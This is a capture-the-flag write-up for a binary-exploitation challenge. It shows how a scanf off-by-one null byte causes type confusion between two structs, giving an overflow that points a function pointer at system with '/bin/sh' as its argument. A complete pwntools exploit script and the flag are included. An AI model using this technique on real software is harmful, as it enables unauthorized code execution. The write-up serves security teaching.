![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/42aa3436-08d6-4504-8585-4849d89f779e)

## Drums are bigger than guitars apparently

Two custom structs are used in this program.  Both structs are different sizes, and are defined as follows:

```c
struct drum
{
    char name[32];
    uint64_t id;
    void* display;
};

struct guitar
{
    char name[16];
    uint64_t id;
    void* display;
};
```

A menu is provided allowing for the following options:

```
1. Borrow a guitar
2. Borrow a drum
3. Name your instrument
4. Display your instrument
5. Exit
```

Let's start by creating and naming a guitar.  The name field of the guitar struct is set like so:

```c
scanf("%16s", guitar->name);
```

This will read 16 bytes from `stdin`, then append a null byte to the end.  Since the `id` field is placed directly after the `name`, we will corrupt the first byte of the `id` with a null byte.

The `name` function that we just used to name the guitar checks whether the instrument is a guitar like so:

```c
if (*(&instrument + 0x10) != 0x31337) {
    // Read 32 bytes for drum
} else {
    // Read 16 bytes for guitar
}
```

By corrupting the `id` of our guitar, we have convinced the program that it is actually a drum.  We can now read 32 bytes into the `name` field, overflowing into and overwriting the entire struct.  We will simultaneously set the `name` to `/bin/sh`, `id` back to `0x31337`, and `display` to the address of `system` (which is conveniently called in an unused function called `fail`) using the following payload.

```py
b'/bin/sh\x00' + cyclic(8) + p64(0x31337) + p64(e.sym['system']
```

Use the menu to "display" the guitar.  It sees that the id is `0x31337` and treats it as a guitar.  It attempts to call `display(guitar->name)` and actually calls `system(guitar->name)` (we have already set `name` to `/bin/sh`).

The final script is very simple.

```py
p.sendline(b'1')
p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'A'*16)
p.sendline(b'3')
p.sendline(b'0')
p.sendline(b'/bin/sh\x00' + cyclic(8) + p64(0x31337) + p64(e.sym['system']))
p.sendline(b'4')
p.sendline(b'0')
```

**flag{D4z3d_and_confus3D_4_s0_l0Ng}**
